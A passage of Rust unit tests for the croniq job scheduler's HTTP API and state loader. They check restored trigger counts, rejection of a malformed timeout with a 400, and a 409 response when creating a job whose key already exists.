            croniq_scheduler::schedule::Schedule::Interval { seconds: 3600 },
            chrono_tz::UTC,
            None,
            None,
            now,
        );
        let mut triggers: HashMap<String, croniq_scheduler::trigger::Trigger> =
            [("sdk:hist".to_string(), restored)].into_iter().collect();
        crate::loader::restore_trigger_states(&mut triggers, &*store, now);
        let mut scheduler = crate::scheduler::SchedulerLoop::new(
            triggers,
            vec![],
            Arc::clone(&store),
            AppState::new(),
        );
        scheduler.apply_command(sched_rx.try_recv().expect("AddJob pushed"));

        let row = store.get_job_state("sdk:hist").unwrap().unwrap();
        assert_eq!(row.fire_count, 7);
        assert_eq!(row.last_fired_at, Some(last));
        assert_eq!(row.next_fire_at, Some(pending));
    }

    /// `handle_create` and `handle_update` refuse a malformed `timeout` since
    /// #559; register stored it (P-4).
    #[tokio::test]
    async fn register_with_malformed_timeout_returns_400() {
        let store = make_store();
        let (state, _rx) = make_state_keep_rx(vec![], Arc::clone(&store), false);
        let (status, body) = post_json(
            server_router(state),
            "/v1/jobs/register",
            serde_json::json!({ "job_key": "sdk:bad", "schedule": "5m", "timeout": "5min" }),
        )
        .await;
        assert_eq!(status, 400);
        assert_eq!(body["error"], "invalid_duration");
        assert!(store.get_job_definition("sdk:bad").unwrap().is_none());
    }

    /// `POST /v1/jobs` on an existing key was an upsert that re-activated a
    /// deactivated job and dropped its tags (P-4). It is a `409` now.
    #[tokio::test]
    async fn create_on_an_existing_key_returns_409_and_changes_nothing() {
        let store = make_store();
        seed_scheduled_job(&store, "api:dup", None);
        let mut job = store.get_job_definition("api:dup").unwrap().unwrap();
        job.is_active = false;
        job.tags = vec!["keep".into()];
        store.create_job_definition(&job).unwrap();
        let state = make_state(vec![], Arc::clone(&store));

        let (status, body) = post_json(
            server_router(state),
            "/v1/jobs",
            serde_json::json!({ "job_key": "api:dup", "description": "again" }),
        )
        .await;
        assert_eq!(status, 409);
        assert_eq!(body["error"], "job_exists");
        let job = store.get_job_definition("api:dup").unwrap().unwrap();
        assert!(!job.is_active);
        assert_eq!(job.tags, vec!["keep".to_string()]);
        assert_eq!(job.description, None);
    }
}
